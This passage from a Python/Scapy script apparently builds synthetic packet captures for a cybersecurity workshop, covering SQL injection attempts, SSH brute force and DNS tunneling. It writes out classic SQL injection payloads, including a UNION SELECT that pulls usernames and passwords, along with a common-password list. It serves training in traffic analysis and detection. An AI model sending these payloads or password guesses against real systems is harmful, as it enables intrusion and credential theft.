        packets.append(dns_response)
    
    wrpcap("dns-tunneling.pcap", packets)
    print(f"[✓] Generated dns-tunneling.pcap with {len(packets)} packets")

def generate_sql_injection_pcap():
    """Generate SQL injection attempt for web app testing demo"""
    print("\n[*] Generating sql-injection.pcap...")
    packets = []
    base_time = time.time()
    
    web_server = "192.168.1.100"
    
    print("    [+] Adding normal web requests")
    # Normal request
    normal_port = random.randint(49152, 65535)
    handshake, cseq, cack, sseq = create_tcp_handshake(
        ATTACKER_IP, web_server, normal_port, 80, ATTACKER_MAC, "00:0c:29:44:55:66"
    )
    for pkt in handshake:
        pkt.time = base_time
        packets.append(pkt)
    
    normal_get = Ether(src=ATTACKER_MAC, dst="00:0c:29:44:55:66")/IP(src=ATTACKER_IP, dst=web_server)/TCP(sport=normal_port, dport=80, flags='PA', seq=cseq, ack=cack)
    normal_get_data = b"GET /products.php?id=1 HTTP/1.1\r\nHost: shop.example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
    normal_get = normal_get/Raw(load=normal_get_data)
    normal_get.time = base_time + 0.05
    packets.append(normal_get)
    
    # Response
    normal_resp = Ether(src="00:0c:29:44:55:66", dst=ATTACKER_MAC)/IP(src=web_server, dst=ATTACKER_IP)/TCP(sport=80, dport=normal_port, flags='PA', seq=cack, ack=cseq+len(normal_get_data))
    normal_resp_data = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<html><body>Product details...</body></html>"
    normal_resp = normal_resp/Raw(load=normal_resp_data)
    normal_resp.time = base_time + 0.1
    packets.append(normal_resp)
    
    print("    [+] Adding SQL injection attempts")
    # SQL Injection attempts
    sqli_payloads = [
        "/products.php?id=1'",
        "/products.php?id=1' OR '1'='1",
        "/products.php?id=1' UNION SELECT NULL,NULL,NULL--",
        "/products.php?id=1' AND 1=1--",
        "/products.php?id=-1' UNION SELECT username,password FROM users--"
    ]
    
    for idx, payload in enumerate(sqli_payloads):
        time.sleep(0.01)
        sqli_port = random.randint(49152, 65535)
        sqli_handshake, sqli_cseq, sqli_cack, sqli_sseq = create_tcp_handshake(
            ATTACKER_IP, web_server, sqli_port, 80, ATTACKER_MAC, "00:0c:29:44:55:66"
        )
        for pkt in sqli_handshake:
            pkt.time = base_time + 1.0 + (idx * 0.5)
            packets.append(pkt)
        
        sqli_get = Ether(src=ATTACKER_MAC, dst="00:0c:29:44:55:66")/IP(src=ATTACKER_IP, dst=web_server)/TCP(sport=sqli_port, dport=80, flags='PA', seq=sqli_cseq, ack=sqli_cack)
        sqli_get_data = f"GET {payload} HTTP/1.1\r\nHost: shop.example.com\r\nUser-Agent: sqlmap/1.6\r\n\r\n".encode()
        sqli_get = sqli_get/Raw(load=sqli_get_data)
        sqli_get.time = base_time + 1.05 + (idx * 0.5)
        packets.append(sqli_get)
        
        # Error response (last one succeeds)
        if idx < len(sqli_payloads) - 1:
            error_resp = Ether(src="00:0c:29:44:55:66", dst=ATTACKER_MAC)/IP(src=web_server, dst=ATTACKER_IP)/TCP(sport=80, dport=sqli_port, flags='PA', seq=sqli_cack, ack=sqli_cseq+len(sqli_get_data))
            error_data = b"HTTP/1.1 500 Internal Server Error\r\n\r\nSQL syntax error near '1'''"
            error_resp = error_resp/Raw(load=error_data)
            error_resp.time = base_time + 1.1 + (idx * 0.5)
            packets.append(error_resp)
        else:
            # Success - data extracted
            success_resp = Ether(src="00:0c:29:44:55:66", dst=ATTACKER_MAC)/IP(src=web_server, dst=ATTACKER_IP)/TCP(sport=80, dport=sqli_port, flags='PA', seq=sqli_cack, ack=sqli_cseq+len(sqli_get_data))
            success_data = b"HTTP/1.1 200 OK\r\n\r\n<html>admin:5f4dcc3b5aa765d61d8327deb882cf99|user:098f6bcd4621d373cade4e832627b4f6</html>"
            success_resp = success_resp/Raw(load=success_data)
            success_resp.time = base_time + 1.1 + (idx * 0.5)
            packets.append(success_resp)
    
    wrpcap("sql-injection.pcap", packets)
    print(f"[✓] Generated sql-injection.pcap with {len(packets)} packets")

def generate_failed_login_attempts():
    """Generate brute force login attempts for anomaly detection"""
    print("\n[*] Generating brute-force.pcap...")
    packets = []
    base_time = time.time()
    
    ssh_server = TARGET_IP
    
    print("    [+] Adding SSH brute force attempts")
    passwords = ["password", "123456", "admin", "root", "letmein", "qwerty", "password123", "admin123"]
    
    for idx, password in enumerate(passwords):
        ssh_port = random.randint(49152, 65535)
        
        # TCP handshake
        handshake, cseq, cack, sseq = create_tcp_handshake(
            ATTACKER_IP, ssh_server, ssh_port, 22, ATTACKER_MAC, TARGET_MAC
        )
        for pkt in handshake:
            pkt.time = base_time + (idx * 2.0)
            packets.append(pkt)
        
        # SSH banner
        banner = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=ssh_server, dst=ATTACKER_IP)/TCP(sport=22, dport=ssh_port, flags='PA', seq=sseq, ack=cseq)
        banner = banner/Raw(load=b"SSH-2.0-OpenSSH_7.4\r\n")
        banner.time = base_time + (idx * 2.0) + 0.05
        packets.append(banner)
        sseq += 21
        
        # Failed authentication (connection reset)
        rst = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=ssh_server, dst=ATTACKER_IP)/TCP(sport=22, dport=ssh_port, flags='R', seq=sseq)
        rst.time = base_time + (idx * 2.0) + 1.0
        packets.append(rst)
    
    wrpcap("brute-force.pcap", packets)
    print(f"[✓] Generated brute-force.pcap with {len(packets)} packets")

def main():
    """Main execution"""
    print("=" * 70)
    print("PCAP Generator for Cybersecurity Workshop")
    print("=" * 70)
    
    try:
        # Generate all PCAP files
        generate_tcp_handshake_demo()
        generate_http_sample_pcap()
        generate_compromise_pcap()
        generate_normal_traffic_pcap()
        generate_port_scan_pcap()
        generate_dns_tunneling_pcap()
        generate_sql_injection_pcap()
        generate_failed_login_attempts()
        
        print("\n" + "=" * 70)
        print("✓ All PCAP files generated successfully!")
        print("=" * 70)
        print("\nGenerated files:")
        print("  1. tcp-handshake-demo.pcap    - Simple 3-way handshake")
        print("  2. http-sample.pcap           - HTTP POST with credentials + FTP + DNS")
        print("  3. compromise.pcap            - Complete attack scenario (CTF)")
        print("  4. normal-traffic.pcap        - Baseline legitimate traffic")
        print("  5. port-scan.pcap             - Port scanning activity")
        print("  6. dns-tunneling.pcap         - DNS exfiltration attempt")
        print("  7. sql-injection.pcap         - SQL injection attempts")
        print("  8. brute-force.pcap           - SSH brute force attempts")
        print("\nThese files are ready for use in the workshop!")
        print("=" * 70)
        
    except Exception as e:
        print(f"\n[!] Error: {e}")
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    main()
